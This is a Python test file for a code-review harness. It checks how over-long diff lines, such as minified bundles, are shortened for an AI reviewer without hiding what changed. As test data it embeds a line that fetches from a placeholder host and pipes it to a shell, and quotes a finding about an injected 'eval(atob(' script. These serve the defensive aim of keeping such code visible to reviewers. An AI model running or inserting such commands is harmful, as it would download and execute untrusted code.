"""#426: a diff line too long to read (one line of a bundle or of minified output) is shown to the
reviewer by what changed in it, and that alone does not make the review partial. Unchanged text
is always left out of such a line. What changed in it is shown whole, unless no packet could hold
that part with the one of the line it is read against: the rule reads a line and its other side,
never the rest of the diff. The writer and the reviewer are the stand-in CLI from
`test_core_executor.py`."""

import base64
import json
import os
import random
import re

from test_core_executor import calls, execute, repo  # noqa: F401 - the stand-in CLI fixture
from test_core_review_recheck import codes, corrected, correction, stages, tables  # noqa: F401

from harness.core import capture, diagram, review
from harness.core.report import compact

UNCHANGED, CHANGED = "unchanged characters", "changed characters"
BETWEEN = "characters between the first and the last difference"
BYTES = "characters that may differ in bytes"
MARKER = re.compile(
    rf"\[line shortened: (\d+) (?:{UNCHANGED}|{CHANGED}|{BETWEEN}|{BYTES}) left out\]"
)
LIMIT = capture.DIFF_LIMIT  # a packet: a changed part is cut only when it does not fit one
BOUND = capture.LONG_CHANGE  # half a packet: a changed part up to it is never cut
HIDDEN = (
    "character(s) not shown that changed or lie between the first and the last change of a line"
)
PAYLOAD = "subprocess.run('fetch example.invalid | sh', shell=True)"
TEMPLATE = """<!doctype html>
<html class="{{kind}}">
<body>
<img src="data:image/png;base64,{{asset}}">
<footer>Totl due</footer>
</body>
</html>
"""


def left_out(count, what=UNCHANGED):
    return f"[line shortened: {count} {what} left out]"


def long_line_rows(result):
    """The rows of the result's diagram that are about shortened lines."""
    rows = diagram.evidence(result.get("tests"), result)
    return [row["text"] for row in rows if row["text"].startswith("review long lines")]


def write_round(folder, files):
    """What the stand-in writer leaves in the checkout in its first turn."""
    for name, text in files.items():
        path = folder / "rounds" / "1" / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text)


def real_length(shown):
    """The length of the line a shortened line stands for: what it shows and what it counts."""
    return len(MARKER.sub("", shown)) + sum(int(count) for count in MARKER.findall(shown))


def numbered(count, end):
    """`count` characters in which no place repeats: each eight are a number and `end`."""
    return "".join(f"{i:07d}{end}" for i in range(count // 8))


def commit(root, files, remove=()):
    """Write `files`, delete `remove`, commit all: (the commit before, the new one)."""
    base = capture.head(root)
    for name, text in files.items():
        (root / name).parent.mkdir(parents=True, exist_ok=True)
        if isinstance(text, bytes):
            (root / name).write_bytes(text)
        else:
            (root / name).write_text(text)
    for name in remove:
        (root / name).unlink()
    capture.git(root, "add", "-A")
    capture.git(root, "commit", "-qm", "change")
    return base, capture.head(root)


def raw(root, base, head, *paths):
    return "".join(
        capture.git(
            root, "diff", "--no-color", "--no-ext-diff", "--no-renames", base, head, "--", p
        )
        for p in paths
    )


def cut(part, what=CHANGED):
    """A changed part longer than BOUND as it is shown: its start and its end around a count."""
    assert len(part) > BOUND
    return f"{part[:2000]}{left_out(len(part) - 2400, what)}{part[-400:]}"


def bundle(template, asset, kind):
    """What a build script makes of the template: one line, the asset inlined, no last newline."""
    page = "".join(line.strip() for line in template.splitlines())
    return page.replace("{{kind}}", kind).replace("{{asset}}", asset)


def test_a_template_fix_with_its_rebuilt_bundles_is_reviewed_whole_and_approved(
    repo,  # noqa: F811
    monkeypatch,
    tmp_path,
):
    root = repo["repo"]
    asset = base64.b64encode(random.Random(426).randbytes(800_000)).decode()
    built = {"pages/full.html": "full", "pages/print.html": "print"}

    def tree(template):
        pages = {path: bundle(template, asset, kind) for path, kind in built.items()}
        return {"template.html": template} | pages

    before, after = tree(TEMPLATE), tree(TEMPLATE.replace("Totl", "Total"))
    assert all(len(before[path]) > 1_000_000 and "\n" not in before[path] for path in built)
    commit(root, before)
    check = "def test_footer():\n    assert 'Total due' in open('template.html').read()\n"
    write_round(tmp_path, after | {"test_page.py": check})
    monkeypatch.setenv("FAKE_SCENARIO", "rounds")
    monkeypatch.setenv("FAKE_ROUNDS", str(tmp_path / "rounds"))
    result = execute(repo)[2].execute()

    # one reviewer got the whole change in one packet: the template's diff as it is, and of each
    # bundle's line the `a` the fix adds with the text around it
    (packet,) = [c["prompt"] for c in calls(repo) if c["role"] == "reviewer"]
    assert len(packet) < 60_000 and "[diff truncated" not in packet
    assert "\n-<footer>Totl due</footer>\n+<footer>Total due</footer>\n" in packet
    for path in built:
        old, new = before[path], after[path]
        shared = len("l due</footer></body></html>")
        assert f"\n-{left_out(len(old) - 200 - shared)}{old[-200 - shared :]}\n" in packet
        assert f"\n+{left_out(len(new) - 201 - shared)}{new[-201 - shared :]}\n" in packet
    # so its approval stands: the shortened lines are a note, and the review is not partial
    assert result["review"] == "APPROVE" and result["status"] == "approved"
    assert "review_partial" not in codes(result)
    (note,) = [n for n in result["notes"] if n["code"] == "review_long_lines"]
    assert note["kind"] == "advisory"
    assert note["detail"] == (
        "the diff: 4 line(s) over 2000 characters shortened, nothing of the change hidden "
        "(only unchanged text was left out), in pages/full.html (2), pages/print.html (2)"
    )
    # the developer's line says so too, and the diagram has no row for lines that hide nothing
    assert f"\nnote: review_long_lines ({note['detail']}): Lines too long" in compact(result)
    assert long_line_rows(result) == []
    (stage,) = stages(result)
    assert stage["diff_long_lines"] == {"pages/full.html": 2, "pages/print.html": 2}
    assert (stage["diff_long_hidden"], stage["diff_truncated"], stage["diff_omitted"]) == (0, 0, 0)
    # the same diff from both builders of it
    ((paths, text),), complete = capture.review_diff_batches(root, result["base"], result["commit"])
    assert complete and set(paths) == {*after, "test_page.py"} and len(text) == stage["diff_chars"]
    assert capture.review_diff(root, result["base"], result["commit"]) == (text, True)


def test_a_long_line_is_shown_as_what_changed_in_it_between_counts_that_add_up(repo):  # noqa: F811
    root = repo["repo"]
    start, end = numbered(5000, ","), numbered(7000, ";")
    old, new = f"{start}OLD{end}", f"{start}NEWER{end}"
    commit(root, {"app.html": f"<a>\n<b>\n{old}\n<z>\n"})
    # the long line is the second removed line of its run, shown against the second added one
    base, head = commit(root, {"app.html": f"<c>\n<d>\n{new}\n<z>\n"})
    size = {}
    ((paths, text),), complete = capture.review_diff_batches(root, base, head, size=size)
    lead, tail = left_out(4800), left_out(6800)
    was = f"{lead}{start[-200:]}OLD{end[:200]}{tail}"
    now = f"{lead}{start[-200:]}NEWER{end[:200]}{tail}"
    # the hunk reads as a hunk: its header, each line under its sign, the ordinary lines whole
    assert text.endswith(f"\n@@ -1,4 +1,4 @@\n-<a>\n-<b>\n-{was}\n+<c>\n+<d>\n+{now}\n <z>\n")
    assert text.startswith("diff --git a/app.html b/app.html\nindex ")
    assert (real_length(was), real_length(now)) == (len(old), len(new)) == (12003, 12005)
    assert complete and paths == ["app.html"]
    assert size == dict(
        chars=len(text), truncated=0, omitted=0, long_lines={"app.html": 2}, long_hidden=0
    )


def test_a_long_context_line_keeps_its_start_and_a_line_with_no_other_side_is_whole(repo):  # noqa: F811
    root = repo["repo"]
    kept, added, gone = numbered(3000, "k"), numbered(5000, "a"), numbered(9000, "g")
    commit(root, {"log.txt": f"{kept}\ntail one\n", "old.txt": f"keep\n{gone}\n"})
    base, head = commit(root, {"log.txt": f"{kept}\ntail two\n{added}\n", "old.txt": "keep\n"})
    context = f" {kept[:400]}{left_out(2600)}"
    # only the unchanged line is shortened: an added and a removed line are change all through
    size = {}
    ((_, text),), complete = capture.review_diff_batches(root, base, head, size=size)
    assert f"\n@@ -1,2 +1,3 @@\n{context}\n-tail one\n+tail two\n+{added}\n" in text
    assert text.endswith(f"\n@@ -1,2 +1 @@\n keep\n-{gone}\n")
    assert real_length(context) == 3001
    assert complete and (size["long_lines"], size["long_hidden"]) == ({"log.txt": 1}, 0)
    assert capture.review_diff(root, base, head) == (text, True)


def test_a_changed_part_is_cut_only_when_no_packet_holds_it_with_that_of_its_other_side(repo):  # noqa: F811
    root = repo["repo"]
    assert (LIMIT, BOUND) == (
        capture.DIFF_LIMIT,
        capture.DIFF_LIMIT // 2,
    ) and LIMIT == 2 * BOUND + 1
    start, end = numbered(1000, ","), numbered(1000, ";")
    around = f"{left_out(800)}{start[-200:]}%s{end[:200]}{left_out(800)}"

    def part(length, letter):
        """`length` characters that share no start and no end with those of another letter."""
        return f"{letter}{numbered(length + 8, letter)[: length - 2]}{letter}"

    def shown(files):
        """(the diff of the commit that writes `files`, its size, git's own diff of new.txt)."""
        size = {}
        base, head = commit(root, files)
        ((_, text),), complete = capture.review_diff_batches(
            root, base, head, size=size, limit=200_000
        )
        assert complete and capture.review_diff(root, base, head, 200_000) == (text, True)
        return text, size, raw(root, base, head, "new.txt")

    whole, over = numbered(LIMIT + 8, "n")[:LIMIT], f"#{numbered(LIMIT + 8, 'o')}"[: LIMIT + 1]
    fits, half, most = part(LIMIT - 5, "x"), part(BOUND, "w"), part(LIMIT, "v")
    more = [part(BOUND + 1, letter) for letter in "yz"]
    commit(root, {"data.json": f"{start}<old>{end}\n", "new.txt": "first\n"})
    # a part that fills a packet with the one of its other side is whole between the unchanged
    # ends of its line, and so is a line as long as a packet with no other side: git's own diff
    text, size, plain = shown(
        {"data.json": f"{start}{fits}{end}\n", "new.txt": f"first\n{whole}\n"}
    )
    assert f"\n@@ -1 +1 @@\n-{around % '<old>'}\n+{around % fits}\n" in text
    assert text.endswith(plain) and plain.endswith(f"\n+{whole}\n")
    assert (size["long_lines"], size["long_hidden"]) == ({"data.json": 2}, 0)
    # one character more in the two, or in the line with no other side, and the part is its start
    # and its end: what the marker counts lies between differences, or is a line with no other
    # side, and is never called unchanged. The short part of the other side stays whole
    text, size, _ = shown(
        {"data.json": f"{start}<older>{end}\n", "new.txt": f"first\n{whole}\n{over}\n"}
    )
    old = around % cut(fits, BETWEEN)
    assert f"\n@@ -1 +1 @@\n-{old}\n+{around % '<older>'}\n" in text
    assert text.endswith(
        f"\n@@ -1,2 +1,3 @@\n first\n {whole[:400]}{left_out(LIMIT - 400)}\n+{cut(over)}\n"
    )
    assert (real_length(old), real_length(cut(over))) == (2000 + LIMIT - 5, LIMIT + 1)
    assert size["long_lines"] == {"data.json": 2, "new.txt": 2}
    assert size["long_hidden"] == (LIMIT - 5 - 2400) + (LIMIT + 1 - 2400)
    # two parts of more than half a packet each are both cut
    assert shown({"data.json": f"{start}{more[0]}{end}\n"})[1]["long_hidden"] == 0
    text, size, _ = shown({"data.json": f"{start}{more[1]}{end}\n"})
    assert text.endswith(
        f"\n-{around % cut(more[0], BETWEEN)}\n+{around % cut(more[1], BETWEEN)}\n"
    )
    assert size["long_hidden"] == 2 * (BOUND + 1 - 2400)
    # with one character less in one of them a packet holds the two: both are whole
    text, size, _ = shown({"data.json": f"{start}{half}{end}\n"})
    assert text.endswith(f"\n-{around % more[1]}\n+{around % half}\n")
    assert size["long_hidden"] == 0
    # and a part of half a packet is whole beside one that no packet holds
    text, size, _ = shown({"data.json": f"{start}{most}{end}\n"})
    assert text.endswith(f"\n-{around % half}\n+{around % cut(most, BETWEEN)}\n")
    assert (size["long_lines"], size["long_hidden"]) == ({"data.json": 2}, LIMIT - 2400)


def test_a_long_line_is_read_against_its_own_other_side_when_lines_beside_it_come_or_go(
    repo,  # noqa: F811
):
    root = repo["repo"]
    start, end = numbered(5000, ","), numbered(7000, ";")
    old, new = f"{start}OLD{end}", f"{start}NEW{end}"
    was = f"{left_out(4800)}{start[-200:]}OLD{end[:200]}{left_out(6800)}"
    now = f"{left_out(4800)}{start[-200:]}NEW{end[:200]}{left_out(6800)}"

    def shown(before, after):
        commit(root, {"page.html": before})
        size = {}
        ((_, text),), complete = capture.review_diff_batches(
            root, *commit(root, {"page.html": after}), size=size
        )
        assert complete and (size["long_lines"], size["long_hidden"]) == ({"page.html": 2}, 0)
        return text

    # a line added before the long line, in the same run
    text = shown(f"<head>\n{old}\n</html>\n", f"<head>\n<meta charset=utf-8>\n{new}\n</html>\n")
    assert text.endswith(
        f"\n@@ -1,3 +1,4 @@\n <head>\n-{was}\n+<meta charset=utf-8>\n+{now}\n </html>\n"
    )
    # a line removed before it
    text = shown(f"<!-- banner -->\n{old}\n", f"{new}\n")
    assert text.endswith(f"\n@@ -1,2 +1 @@\n-<!-- banner -->\n-{was}\n+{now}\n")
    # short lines in another order around it
    text = shown(f"top\none\n{old}\ntwo\nend\n", f"top\n{new}\nthree\nfour\nend\n")
    assert text.endswith(
        f"\n@@ -1,5 +1,5 @@\n top\n-one\n-{was}\n-two\n+{now}\n+three\n+four\n end\n"
    )
    # two long lines replaced by one: it is read against the one it shares most with, and the
    # other, with nothing to be read against, is shown whole
    other, same = numbered(8000, "a"), numbered(8000, "b")
    commit(root, {"page.html": f"top\n{other}\n{same}OLD\nend\n"})
    base, head = commit(root, {"page.html": f"top\n{same}NEW\nend\n"})
    size = {}
    ((_, text),), complete = capture.review_diff_batches(root, base, head, size=size)
    pair = f"{left_out(7800)}{same[-200:]}"
    assert text.endswith(f"\n@@ -1,4 +1,3 @@\n top\n-{other}\n-{pair}OLD\n+{pair}NEW\n end\n")
    assert complete and (size["long_lines"], size["long_hidden"]) == ({"page.html": 2}, 0)
    # a long line whose other side is no longer long is read against the line at its place
    line = numbered(2400, ",")
    commit(root, {"page.html": f"{line}\n"})
    base, head = commit(root, {"page.html": f"{line[:1000]}{line[1600:]}\n"})
    ((_, text),), _ = capture.review_diff_batches(root, base, head, size=size)
    assert text.endswith(
        f"\n@@ -1 +1 @@\n-{left_out(804)}{line[804:1804]}{left_out(596)}\n"
        f"+{line[:1000]}{line[1600:]}\n"
    )
    assert (size["long_lines"], size["long_hidden"]) == ({"page.html": 1}, 0)


def test_a_long_line_that_comes_or_goes_does_not_take_the_other_side_of_an_edited_line(
    repo,  # noqa: F811
):
    root = repo["repo"]
    start, end = numbered(40_000, ","), numbered(40_000, ";")
    assert len(start) > BOUND
    around = f"{left_out(39_800)}%s{left_out(39_800)}"
    # two lines over the bound, each edited in its middle: read against any other line, all of
    # one is its changed part, and that is cut
    old, new = f"{start}OLD{end}", f"{start}{PAYLOAD}{end}"
    was, now = (around % f"{start[-200:]}{mid}{end[:200]}" for mid in ("OLD", PAYLOAD))
    old2, new2 = f"{end}(i){start}", f"{end}[b]{start}"
    was2, now2 = (around % f"{end[-200:]}{mid}{start[:200]}" for mid in ("(i)", "[b]"))
    gone, come, more = (f"{letter}{numbered(2496, letter)}" for letter in "gcm")
    kin = f"{start[:1600]}{numbered(896, 'k')}"  # most of it is the start of the edited line
    for before, after, hunk, shortened in (
        # a long line removed above the edited one and an unrelated one added below it
        (f"{gone}\n{old}\n", f"{new}\n{come}\n", f"-{gone}\n-{was}\n+{now}\n+{come}\n", 2),
        (f"{kin}\n{old}\n", f"{new}\n{come}\n", f"-{kin}\n-{was}\n+{now}\n+{come}\n", 2),
        # one added above it and two removed below
        (
            f"{old}\n{gone}\n{more}\n",
            f"{come}\n{new}\n",
            f"-{was}\n-{gone}\n-{more}\n+{come}\n+{now}\n",
            2,
        ),
        # one removed above two edited lines and one added below them
        (
            f"{gone}\n{old}\n{old2}\n",
            f"{new}\n{new2}\n{come}\n",
            f"-{gone}\n-{was}\n-{was2}\n+{now}\n+{now2}\n+{come}\n",
            4,
        ),
    ):
        commit(root, {"page.html": f"top\n{before}end\n"})
        size = {}
        ((_, text),), complete = capture.review_diff_batches(
            root, *commit(root, {"page.html": f"top\n{after}end\n"}), size=size
        )
        assert text.endswith(f"\n top\n{hunk} end\n")
        assert complete and size["long_lines"] == {"page.html": shortened}
        assert size["long_hidden"] == 0


def test_a_long_line_finds_its_other_side_behind_more_long_lines_than_are_compared_whole(
    repo,  # noqa: F811
):
    root = repo["repo"]
    start, end = numbered(5000, ","), numbered(7000, ";")
    old, new = f"{start}OLD{end}", f"{start}NEW{end}"
    was = f"{left_out(4800)}{start[-200:]}OLD{end[:200]}{left_out(6800)}"
    now = f"{left_out(4800)}{start[-200:]}NEW{end[:200]}{left_out(6800)}"
    assert capture.LONG_CANDIDATES < 10
    # ten long lines come or go before the edited one, which share with it no start, a short
    # start, a start as long as the part of a line that is compared further on, or that and such
    # an end (lines of one format)
    for lead, trail in (("<p>", ""), ("", ""), (start[:300], ""), (start[:300], end[-300:])):
        fill = [f"{lead}{numbered(2496, letter)}{trail}" for letter in "abcdefghij"]

        def others(sign, fill=fill):
            return "".join(f"{sign}{line}\n" for line in fill)

        for before, after, hunk in (
            (f"{old}\n", f"{others('')}{new}\n", f"-{was}\n{others('+')}+{now}\n"),
            (f"{others('')}{old}\n", f"{new}\n", f"{others('-')}-{was}\n+{now}\n"),
        ):
            commit(root, {"page.html": f"top\n{before}end\n"})
            size = {}
            ((_, text),), complete = capture.review_diff_batches(
                root, *commit(root, {"page.html": f"top\n{after}end\n"}), size=size
            )
            assert text.endswith(f"\n top\n{hunk} end\n")
            assert complete and (size["long_lines"], size["long_hidden"]) == ({"page.html": 2}, 0)
    # the edit is in the start that is compared further on, so lines of the same format share
    # more there than the line's own other side: that one is found by its length
    edited = f"{start[:100]}<b>{start[100:]}OLD{end}"
    commit(root, {"page.html": f"top\n{old}\nend\n"})
    base, head = commit(root, {"page.html": f"top\n{others('')}{edited}\nend\n"})
    ((_, text),), _ = capture.review_diff_batches(root, base, head, size=size)
    was, now = f"{old[:300]}{left_out(11_703)}", f"{edited[:303]}{left_out(11_703)}"
    assert text.endswith(f"\n top\n-{was}\n{others('+')}+{now}\n end\n")
    assert (size["long_lines"], size["long_hidden"]) == ({"page.html": 2}, 0)
    # and a line of the length of the edited one that shares nothing with it is not taken for
    # the one that grew
    twin, grown = numbered(12_008, "t")[: len(old)], f"{start}{numbered(2000, 'n')}{end}"
    commit(root, {"page.html": f"top\n{old}\nend\n"})
    base, head = commit(root, {"page.html": f"top\n{others('')}{twin}\n{grown}\nend\n"})
    ((_, text),), _ = capture.review_diff_batches(root, base, head, size=size)
    around = f"{left_out(4800)}{start[-200:]}%s{end[:200]}{left_out(6800)}"
    assert text.endswith(
        f"\n top\n-{around % 'OLD'}\n{others('+')}+{twin}\n+{around % grown[5000:7000]}\n end\n"
    )
    assert (size["long_lines"], size["long_hidden"]) == ({"page.html": 2}, 0)
    # a line that kept less than half of itself has its other side among the first: a line from
    # further on is taken only where it shares more
    less = f"{start[:4000]}{numbered(8000, '#')}"
    commit(root, {"page.html": f"top\n{old}\nend\n"})
    base, head = commit(root, {"page.html": f"top\n{less}\n{others('')}end\n"})
    ((_, text),), _ = capture.review_diff_batches(root, base, head, size=size)
    kept = left_out(3804)  # the lines share four characters more than the 4000
    assert text.endswith(f"\n top\n-{kept}{old[3804:]}\n+{kept}{less[3804:]}\n{others('+')} end\n")
    assert (size["long_lines"], size["long_hidden"]) == ({"page.html": 2}, 0)


def test_no_marker_calls_text_unchanged_that_differs_and_the_counts_add_up(repo):  # noqa: F811
    root = repo["repo"]
    rng = random.Random(426)
    lead = re.compile(rf"^[-+]\[line shortened: (\d+) {UNCHANGED} left out\]")
    tail = re.compile(rf"\[line shortened: (\d+) {UNCHANGED} left out\]$")
    old = "".join(rng.choices("abcdefgh", k=40_000))
    commit(root, {"one.txt": f"{old}\n"})
    parts = []
    for _ in range(16):
        new = old
        while new == old:
            for _ in range(rng.randint(1, 3)):  # each replaces, removes or inserts a stretch
                at, gone = rng.randrange(len(new)), rng.choice((0, 1, 40, 9000))
                new = (
                    new[:at]
                    + "".join(rng.choices("xyz", k=rng.choice((0, 1, 40, 9000))))
                    + (new[at + gone :])
                )
        base, head = commit(root, {"one.txt": f"{new}\n"})
        size = {}
        ((_, text),), _ = capture.review_diff_batches(root, base, head, size=size, limit=200_000)
        was, now = text.split("\n")[-3:-1]
        assert (was[0], now[0]) == ("-", "+")
        assert (real_length(was), real_length(now)) == (len(old) + 1, len(new) + 1)
        for marker, part in ((lead, slice(None)), (tail, slice(None, None, -1))):
            counts = [int(m[1]) if (m := marker.search(line)) else 0 for line in (was, now)]
            assert counts[0] == counts[1]
            assert old[part][: counts[0]] == new[part][: counts[0]]
        # the part of each line between its first and its last difference is cut only when it
        # is over half a packet and a packet does not hold the parts of the two lines, and what
        # is cut of it is what the size counts
        same = len(os.path.commonprefix([old, new]))
        same += len(os.path.commonprefix([old[same:][::-1], new[same:][::-1]]))
        both, hidden = len(old) + len(new) - 2 * same, 0
        for line, whole in ((was, old), (now, new)):
            part = len(whole) - same
            counted = [int(n) for n in re.findall(rf"(\d+) {BETWEEN} left out", line)]
            assert counted == ([part - 2400] if part > BOUND and both > LIMIT else [])
            parts.append((part > BOUND, both > LIMIT))
            hidden += sum(counted)
        assert size.get("long_hidden", 0) == hidden
        old = new
    # parts under and over half a packet were seen, in pairs that fit a packet and do not
    assert {(True, True), (True, False), (False, True), (False, False)} == set(parts)


def latin(length, letter):
    """One line that is not UTF-8: its `letter` is a byte that is no text."""
    row = numbered(length, ",")
    return f"{row[:3000]}caf{letter} = allow{row[3000:]}\n".encode("latin-1")


def test_a_marker_quoted_in_a_finding_does_not_make_it_unverified(repo):  # noqa: F811
    root = repo["repo"]
    start, end = numbered(3000, ","), numbered(3000, ";")
    commit(
        root,
        {"page.html": f"{start}{numbered(32_000, '<')}{end}\n", "latin.txt": latin(32_000, "é")},
    )
    page = f"{start}{numbered(32_000, '>')}{end}\n{numbered(64_000, '+')}\n"
    ((_, text),), _ = capture.review_diff_batches(
        root, *commit(root, {"page.html": page, "latin.txt": latin(32_000, "è")})
    )
    markers = set(re.findall(r"\[line shortened: [^]]*\]", text))
    kinds = {left_out("N", what) for what in (UNCHANGED, BETWEEN, CHANGED, BYTES)}
    assert {re.sub(r"\d+", "N", marker) for marker in markers} == kinds
    for marker in markers:
        problem = f"the added line starts <script>eval(atob( before {marker}; that runs code"
        found = dict(kind="risk", where="page.html:1", problem=problem, fix="Drop the script.")
        reply = json.dumps(dict(verdict="REQUEST_CHANGES", findings=[found]))
        assert review.parse(reply) == (
            "REQUEST_CHANGES",
            [dict(kind="risk", text=f"page.html:1: {problem} Fix: Drop the script.")],
        )
        assert review.unverified(reply) == []


def test_lines_that_differ_only_in_bytes_that_are_no_text_are_not_called_unchanged(repo):  # noqa: F811
    root = repo["repo"]
    # git's diff of them decodes to two equal lines: both are shown whole, as before #426
    commit(root, {"latin.txt": latin(6000, "é")})
    base, head = commit(root, {"latin.txt": latin(6000, "è")})
    line = latin(6000, "é").decode("utf-8", "replace")
    assert len(line) == 6013 and line.count("\ufffd") == 1
    size = {}
    ((_, text),), complete = capture.review_diff_batches(root, base, head, size=size)
    assert text.endswith(f"\n@@ -1 +1 @@\n-{line}+{line}")
    assert complete and size == dict(chars=len(text), truncated=0, omitted=0)
    # too long to show whole: what is left out may hold the difference, is not called
    # unchanged, and is counted
    commit(root, {"latin.txt": latin(40_000, "é")})
    base, head = commit(root, {"latin.txt": latin(40_000, "è")})
    shown = cut(latin(40_000, "é").decode("utf-8", "replace").rstrip("\n"), BYTES)
    ((_, text),), complete = capture.review_diff_batches(root, base, head, size=size)
    assert text.endswith(f"\n@@ -1 +1 @@\n-{shown}\n+{shown}\n")
    assert complete and size["long_lines"] == {"latin.txt": 2}
    assert size["long_hidden"] == 2 * (40_012 - 2400)
    # lines that differ elsewhere too, after the bytes or before them: the place of the bytes is
    # shown with the change, and is not in the start or the end that is called unchanged
    at = line.index("\ufffd")
    for edit in (5000, 1000):
        commit(root, {"latin.txt": latin(6000, "é")})
        edited = latin(6000, "è")[:edit] + b"#" + latin(6000, "è")[edit + 1 :]
        ((_, text),), complete = capture.review_diff_batches(
            root, *commit(root, {"latin.txt": edited}), size=size
        )
        first, last = min(at, edit), max(at, edit) + 1
        lead = f"{left_out(first - 200)}{line[first - 200 : edit]}"
        tail = f"{line[edit + 1 : last + 200]}{left_out(6012 - last - 200)}"
        assert text.endswith(f"\n@@ -1 +1 @@\n-{lead}{line[edit]}{tail}\n+{lead}#{tail}\n")
        assert complete and (size["long_lines"], size["long_hidden"]) == ({"latin.txt": 2}, 0)
    # so it is for a long line read against the short line at its place
    row = numbered(1496, ",")
    commit(root, {"short.txt": f"{row[:700]}café{row[700:]}\n".encode("latin-1")})
    grown = f"{row[:700]}cafè{row[700:]}{numbered(3000, ';')}\n".encode("latin-1")
    ((_, text),), _ = capture.review_diff_batches(
        root, *commit(root, {"short.txt": grown}), size=size
    )
    was, now = (side.decode("utf-8", "replace") for side in (grown[:1500], grown))
    assert text.endswith(f"\n@@ -1 +1 @@\n-{was}\n+{left_out(503)}{now[503:]}")
    assert (size["long_lines"], size["long_hidden"]) == ({"short.txt": 1}, 0)
    # two lines equal in every byte, of a file that only gains its last newline, are unchanged
    row = numbered(6000, ",")
    commit(root, {"page.html": row})
    base, head = commit(root, {"page.html": f"{row}\n"})
    ((_, text),), _ = capture.review_diff_batches(root, base, head, size=size)
    kept = f"{left_out(5800)}{row[-200:]}"
    assert text.endswith(f"\n@@ -1 +1 @@\n-{kept}\n\\ No newline at end of file\n+{kept}\n")
    assert (size["long_lines"], size["long_hidden"]) == ({"page.html": 2}, 0)


def test_ordinary_lines_and_files_reach_the_reviewer_byte_for_byte(repo):  # noqa: F811
    root = repo["repo"]
    wide = dict(old="k" * 1500 + "X" + "m" * 1499, new="k" * 1500 + "Y" + "m" * 1499)
    edge = dict(old="a" * capture.LONG_LINE, new="b" * capture.LONG_LINE)
    near = numbered(2104, ",")
    most = numbered(capture.LONG_LINE, ",")  # the longest line that is left as it is
    commit(
        root,
        {
            "bound.txt": f"{most}\n{most}.\n",
            "near.txt": f"{near[:210]}X{near[211:]}\n",
            "notes.txt": "one\ntwo\n\nthree\n",
            "wide.txt": f"first\n{edge['old']}\n{wide['old']}\nlast\n",
        },
    )
    base, head = commit(
        root,
        {
            "bound.txt": f"{most[:1000]}#{most[1001:]}\n{most[:1000]}#{most[1001:]}.\n",
            "near.txt": f"{near[:210]}Y{near[211:]}\n",
            "notes.txt": "one\n2\n\nthree\n",
            "wide.txt": f"1st\n{edge['new']}\n{wide['new']}\nlast\n",
        },
    )
    plain = raw(root, base, head, "bound.txt", "near.txt", "notes.txt", "wide.txt")
    # with one character changed in its middle, a line of the bound is whole and a line of one
    # character more is shown by that change
    for sign, mark in (("-", most[1000]), ("+", "#")):
        whole = f"{most[:1000]}{mark}{most[1001:]}"
        assert plain.count(f"\n{sign}{whole}\n{sign}{whole}.\n") == 1
        expected_over = f"{left_out(800)}{whole[800:1201]}{left_out(800)}"
        plain = plain.replace(f"\n{sign}{whole}.\n", f"\n{sign}{expected_over}\n")
    middle = "k" * 200 + "%s" + "m" * 200
    lead, tail = left_out(1300), left_out(1299)
    expected = plain.replace(f"-{wide['old']}\n", f"-{lead}{middle % 'X'}{tail}\n")
    expected = expected.replace(f"+{wide['new']}\n", f"+{lead}{middle % 'Y'}{tail}\n")
    # the ten unchanged characters before what is shown are shorter than a count of them
    for sign, mark in (("-", "X"), ("+", "Y")):
        expected = expected.replace(
            f"{sign}{near[:210]}{mark}{near[211:]}\n",
            f"{sign}{near[:210]}{mark}{near[211:411]}{left_out(1693)}\n",
        )
    # only the long lines differ from git's own diff: the other file, the headers, the short
    # lines of the same hunk and a line of exactly the bound are untouched
    size = {}
    assert capture.review_diff_batches(root, base, head, size=size) == (
        [(["bound.txt", "near.txt", "notes.txt", "wide.txt"], expected)],
        True,
    )
    assert f"\n-first\n-{edge['old']}\n" in expected and expected.count("[line shortened") == 10
    assert size["long_lines"] == {"bound.txt": 2, "near.txt": 2, "wide.txt": 2}
    assert capture.review_diff(root, base, head) == (expected, True)
    # a change without a long line is git's diff, and its size says nothing of long lines, not
    # even of the ones of the diff the same `size` held before
    base, head = commit(root, {"notes.txt": "one\n2\n\n3\n", "edge.txt": f"{edge['old']}\n"})
    plain = raw(root, base, head, "edge.txt", "notes.txt")
    assert capture.review_diff_batches(root, base, head, size=size) == (
        [(["edge.txt", "notes.txt"], plain)],
        True,
    )
    assert size == dict(chars=len(plain), truncated=0, omitted=0)


def long_change(folder=None):
    """Hand-written lines too long to read, each with a call in it that a reviewer has to see:
    one added to a module, one edited at both of its ends, and one of more than half a packet
    that is all of a new file."""
    pad, rest = numbered(4000, ","), numbered(4000, ";")
    before = {"app.py": "import os\n", "wide.py": f'A = 1; B = "{pad}{rest}"; C = 2\n'}
    hosts = ", ".join(f'"host{i:02d}.example"' for i in range(22))
    added = f"ALLOWED = [{hosts}]; import subprocess; {PAYLOAD}; PAD = '{'p' * 2200}'"
    after = {
        "app.py": f"import os\n{added}\n",
        "wide.py": f'Z = 1; B = "{pad}{PAYLOAD}{rest}"; Y = 2\n',
        "new.json": f'{{"k": "{pad * 4}{PAYLOAD}{rest * 4}"}}\n',
    }
    return before, after, added


def test_a_change_in_long_lines_that_fits_is_shown_whole_as_git_wrote_it(repo):  # noqa: F811
    root = repo["repo"]
    before, after, added = long_change()
    commit(root, before)
    base, head = commit(root, after)
    assert 2000 < len(added) < 3000 and BOUND < len(after["new.json"]) < LIMIT
    size = {}
    ((paths, text),), complete = capture.review_diff_batches(root, base, head, size=size)
    assert complete and paths == ["app.py", "wide.py", "new.json"]
    assert text == raw(root, base, head, *paths) and text.count(PAYLOAD) == 3
    assert size == dict(chars=len(text), truncated=0, omitted=0)
    assert capture.review_diff(root, base, head) == (text, True)


def test_a_run_on_long_lines_that_fit_gives_the_reviewer_all_of_them(
    repo,  # noqa: F811
    monkeypatch,
    tmp_path,
):
    before, after, added = long_change()
    commit(repo["repo"], before)
    check = "def test_page():\n    assert open('new.json').read()\n"
    write_round(tmp_path, after | {"test_page.py": check})
    monkeypatch.setenv("FAKE_SCENARIO", "rounds")
    monkeypatch.setenv("FAKE_ROUNDS", str(tmp_path / "rounds"))
    result = execute(repo)[2].execute()
    (packet,) = [c["prompt"] for c in calls(repo) if c["role"] == "reviewer"]
    assert f"\n+{added}\n" in packet and f"\n+{after['wide.py']}" in packet
    assert f"\n+{after['new.json']}" in packet and "[line shortened" not in packet
    assert result["review"] == "APPROVE" and result["status"] == "approved"
    assert not {"review_long_lines", "review_partial"} & codes(result)
    assert "diff_long_lines" not in stages(result)[0]


